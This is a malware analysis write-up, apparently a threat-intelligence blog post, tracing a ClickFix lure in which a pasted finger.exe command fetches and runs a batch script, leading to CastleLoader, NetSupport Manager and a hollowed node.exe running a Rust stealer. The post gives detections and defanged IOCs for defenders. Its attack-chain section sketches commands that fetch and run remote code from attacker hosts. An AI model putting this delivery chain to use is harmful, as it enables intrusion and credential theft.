---
id: castleloader-finger-hollowed-agent
title: "ClickFix, CastleLoader, and the Second node.exe"
summary: "A finger.exe ClickFix paste leads to CastleLoader, a Node.js launcher that hollows a second node.exe, and a Rust remote-access and stealer agent. Only two of five sandbox runs were given any tasks."
category: DFIR
date: 2026-10-12
tags: [clickfix, delivery-chain, process-injection, rat, malware, windows, castleloader, netsupport]
---

# ClickFix, CastleLoader, and the Second node.exe

*Lab analysis of vendor sandbox runs: no client data. IOCs shared for defensive use.*

## TL;DR

- A ClickFix paste abuses `finger.exe` to stage IronPython, shellcode, and the CastleLoader core.
- CastleLoader delivered NetSupport Manager plus a Node.js launcher that hollows a second `node.exe` with a 19.5 MB Rust RAT/stealer.
- Only two of five sandbox runs received tasking; decoding one quiet check-in showed an empty `tasks: {}` reply.
- The Rust agent queried `homelygrill[.]com` directly without firing its built-in Steam dead-drop resolver, and the domain wasn't found in the binary.

```
CLASS   : ClickFix loader -> dual RAT / stealer
VECTOR  : Win+R paste -> finger.exe -> IronPython
IMPLANT : CastleLoader -> NetSupport Manager + Rust agent (v0.2.109)
C2      : elrianda[.]com (loader) / homelygrill[.]com (agent WS)
IMPACT  : Hidden desktop, keylogging, browser/wallet/Telegram theft
```

## Attack Chain

<!-- chain -->

```
Win+R paste: cmd /c ... finger <id>@searperfect[.]com → returned lines run as a batch
  → curl IronPython from GitHub → ipyw32 -c (zlib + base64 Python)
  → hxxps://elrianda[.]com/<guid>/timer3 (XOR, shellcode from an executable heap)
  → stage 1 shellcode → GET /<guid>/v3 (RC4) → stage 2 → CastleLoader core
  → ChaCha20 get_tasks → three tasks
      ├─ obalakino[.]com .../default → RC4 → ZIP → NetSupport Manager, silent
      └─ kiriosyka[.]com .../sqr-viewertr3 → RC4 → ZIP → node.exe + index.js
           → two AES-GCM blobs → blob 1 hollows a second node.exe with blob 2
           → Rust agent → WebSocket to homelygrill[.]com
```

## Analysis

### 1. Initial access to CastleLoader

The lure is a `cmd /c` one-liner that queries `searperfect[.]com` with `finger.exe` and executes the response as a batch script. That script pulls IronPython 3.4.2 from GitHub, restarts `explorer.exe`, and runs a zlib-compressed Python stager.

The stager fetches `timer3` from `elrianda[.]com` (TLS verification off), strips sprinkled Cyrillic characters from its Base64, XOR-decodes a 6 KB shellcode with a 23-byte key, and executes it from an executable heap. The shellcode resolves APIs by hash, downloads `/v3`, RC4-decrypts it using the file's first 64 bytes, and transfers execution via a `ReplaceTextW` hook—mapping the CastleLoader core into memory (tagged CastleLoader by ANY.RUN, VirusTotal, and Hybrid Analysis, with 11 details matching public reporting).

CastleLoader checks in with a 31-character `User-Agent` token and exchanges ChaCha20-encrypted Base64 payloads using a hardcoded 44-byte key/nonce. It aborts on CIS-language systems (unless a marker file exists) and optionally on VMware. Across five sandbox runs, only two received tasks; decoding one quiet reply returned `tasks: {}`, another matched its byte size, and a simulated run hit a 404.

### 2. NetSupport and the hollowed node.exe

Tasking dropped two payloads: a silent NetSupport Manager install from `obalakino[.]com` (two gateways on port 725) and a 55 MB ZIP from `kiriosyka[.]com` unpacked to `C:\ProgramData\NodeView\` containing `node.exe`, an obfuscated `index.js`, `ffi-rs`, and two GUID-named `.tmp` blobs.

`index.js` is only a launcher: it decrypts both blobs with AES-256-GCM, starts blob 1 in a thread, and hands it blob 2. Resolving the 32-byte AES key statically with an arithmetic-only parser (without executing `index.js`) decrypted both blobs with valid GCM tags. Hashing Windows DLL export names resolved all 49 of blob 1's dynamic API imports in classic process-hollowing order (suspended `CreateProcessW`, memory write, thread context update, resume), matching the two `node.exe` processes observed in ANY.RUN #4:

```
Launcher : node.exe index.js   (40 loaded modules)  -> flagged "Application launched itself"
Hollowed : node.exe index.js   (87 loaded modules)  -> WebSocket C2 + credential/wallet theft
Agent log: injected host (node.exe)
```

### 3. The Rust agent

Blob 2 is `onedriveupdater.exe`, a 19.5 MB Rust agent compiled ~15 hours before the run. The decrypted PE contains the exact sandbox log strings (`kbd watcher installed`, `task uploaded`), version `0.2.109`, and the reinstaller mutex, tying the binary directly to the dynamic run.

Over WebSocket, the server pushes keyboard-monitor rules for 35 browsers, wallets, and password managers. The binary also implements hidden-desktop control, webcam capture, a remote shell, and browser/wallet/Telegram theft staged as `data.zip`. It spawns `--watch` and `--plnag` copies the same way; `--plnag` displays a fake Windows Phone Link prompt whose buttons open the real app (likely to nudge phone pairing, unconfirmed).

Persistence uses a logon task (`\WebViewNode`) plus a two-hour reinstaller task (`\RuntimeUtil`) pulling from `liokida[.]com`. Although the binary includes a Steam profile dead-drop resolver, it never fired—the agent queried `homelygrill[.]com` directly with no prior Steam lookup or `/health` probe.

## Timeline

Times are relative to the loader's first C2 DNS lookup in ANY.RUN #4. The Rust agent's first observed lookup is marked separately.

```
T+46 s   cmd /c cd %ProgramData%\NodeView && node.exe index.js; the launcher node.exe starts
T+51 s   second node.exe starts; it starts the --watch and --plnag copies within a second
T+53 s   agent's first observed DNS lookup of homelygrill[.]com
T+2 min  WebSocket upgrade; the server pushes the keyboard-monitor rules
T+6 min  NetSupport client32.exe starts from a scheduled task
T+16 min crypto-wallet access flagged by the sandbox
```

## Open Questions

- **C2 discovery:** `homelygrill[.]com` does not appear in the decrypted Rust binary in plaintext, UTF-16, reversed, Base64, hex, XOR, or split chunks, and the Steam resolver never fired.
- **Tasking gate:** Only ANY.RUN #4 received tasks among the three live, unproxied sandbox runs; one quiet reply decoded to `tasks: {}`, and the other matched its size (unverified).

## Detection

- **`finger.exe` execution:** Alert on any `finger.exe` invocation—rarely legitimate, and here its stdout was executed as a batch script.
- **Self-spawning `node.exe` in `ProgramData`:** Hunt for `node.exe` under `C:\ProgramData\` spawning a child `node.exe` (launcher -> hollowed host).
- **Module-count / image anomaly:** Compare in-memory `node.exe` against disk; hollowed copies loaded 87 modules vs. the launcher's 40.
- **Agent WebSocket C2:** `node.exe` opening a WebSocket to `/api/v1/agent/ws` on a rare or newly registered domain.
- **Silent NetSupport staging:** `client32.exe` running from `C:\ProgramData\...\Network` via scheduled task and connecting to a gateway on port 725.

## ATT&CK

| ID | Technique | Where |
|----|-----------|-------|
| T1204.004 | User Execution: Malicious Copy and Paste | ClickFix `finger` paste |
| T1059.003 | Command and Scripting Interpreter: Windows Command Shell | the lure and the batch it returns |
| T1059.006 | Command and Scripting Interpreter: Python | IronPython stager and `timer3` |
| T1059.007 | Command and Scripting Interpreter: JavaScript | `index.js` launcher |
| T1620 | Reflective Code Loading | shellcode in an executable heap; stage 3 mapped in memory |
| T1105 | Ingress Tool Transfer | IronPython, `/v3`, both payloads |
| T1027.007 | Obfuscated Files or Information: Dynamic API Resolution | djb2 hashing in the shellcode, the loader and blob 1 |
| T1497.001 | Virtualization/Sandbox Evasion: System Checks | the VMware check |
| T1573.001 | Encrypted Channel: Symmetric Cryptography | ChaCha20 containers, RC4 payloads |
| T1071.001 | Application Layer Protocol: Web Protocols | HTTPS and WebSocket |
| T1055.012 | Process Injection: Process Hollowing | blob 1 into a second `node.exe` |
| T1219.002 | Remote Access Tools: Remote Desktop Software | NetSupport Manager |
| T1053.005 | Scheduled Task/Job: Scheduled Task | `\WebViewNode`, `\RuntimeUtil` |
| T1056.001 | Input Capture: Keylogging | keyboard monitor |
| T1555.003 | Credentials from Password Stores: Credentials from Web Browsers | browser theft |
| T1113 | Screen Capture | hidden-desktop viewer |
| T1125 | Video Capture | webcam |
| T1102.001 | Web Service: Dead Drop Resolver | Steam resolver (in the code, not seen used) |

## IOCs

### Network

```
searperfect[.]com                                   finger server (lure)
elrianda[.]com                                      C2: timer3, /v3, tasking (185[.]168[.]208[.]41, unverified)
kiriosyka[.]com                                     payload host (167[.]148[.]201[.]39)
obalakino[.]com                                     payload host (23[.]94[.]252[.]14)
homelygrill[.]com                                   agent C2, WebSocket /api/v1/agent/ws (89[.]185[.]80[.]28)
liokida[.]com                                       reinstall host
lepetitzincdetroit[.]com:725                        NetSupport gateway
screening-consulting[.]com:725                      NetSupport gateway
```

### Hashes

```
CastleLoader core   d5878ead5480e30c6e5fca5071064c1d7b40b85cfbcc26f30a293c8bc3515b63
default (ZIP)       5724d6213a8db24abdc1fbf7cc23ce845cb2de98f5fcc0ec3a4fdf365e2b0f9f
client32.exe        0bec75c57ab96bfa53861dcc582bfb6b204d3a83964fbb581371f27dd3fb7ee6
index.js            abf4071fd91db063b5b0a168022f0e63c53e81d59b181c92207eb608e113f878
blob 1 (.tmp)       a562c914bd83e551eecc60fcf53264dab955711121b32af3a6313b19cbfdb92d
blob 2 (.tmp)       c920606aa78ac40330dca86a8144d7a10419552a7774f5571552b9bd0f062710
blob 1 (decrypted)  7ef943cb1e04e6356d8beb522f3ad38b1119746c59182cb870da76ac4d528c24
blob 2 (decrypted)  05cbcd7f44f9c2ddff261d12cd65b2c71b5eacadf27207647532b69683a28ce3
```

### Host

```
C:\ProgramData\NodeView\               node.exe, index.js, ffi-rs, two GUID-named .tmp files
C:\ProgramData\Prodclear\Packages\Network\   NetSupport client32.exe
C:\ProgramData\wuboot.dbg, wuboot.diag  agent debug files
Scheduled tasks: \WebViewNode (logon), \RuntimeUtil (every 2 hours)
Mutex (reinstaller): Local\WUStateMgr_2f9a
Window classes: kplnagwnd, plnagctl
Agent PDB: onedriveupdater.pdb; imphash 2557566ebefe5ec575dac931a1095380; version 0.2.109
Launcher command: cmd /c cd %ProgramData%\NodeView && node.exe index.js
```
